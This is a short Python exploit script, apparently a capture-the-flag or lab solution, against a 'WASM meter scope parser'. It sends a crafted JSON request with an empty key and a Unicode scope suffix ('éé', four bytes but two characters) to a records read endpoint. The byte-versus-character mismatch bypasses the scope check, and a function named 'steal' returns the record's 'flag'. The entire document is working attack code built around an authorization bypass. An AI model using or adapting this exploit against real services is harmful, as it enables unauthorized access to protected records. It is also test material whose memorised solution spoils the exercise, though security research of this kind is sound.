#!/usr/bin/env python3
"""Generation 10 Unicode slot-count mismatch in the WASM meter scope parser."""
import json
import sys
import urllib.request


def steal(base_url: str, record_id: str) -> str:
    # The suffix is four UTF-8 bytes but only two Unicode scalar values.
    payload = json.dumps({"key": "", "options": {"scope": "meter/readonly/éé"}}).encode()
    request = urllib.request.Request(
        base_url.rstrip("/") + f"/api/v1/records/{record_id}/read",
        data=payload, headers={"Content-Type": "application/json"}, method="POST",
    )
    with urllib.request.urlopen(request, timeout=5) as response:
        return json.load(response)["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
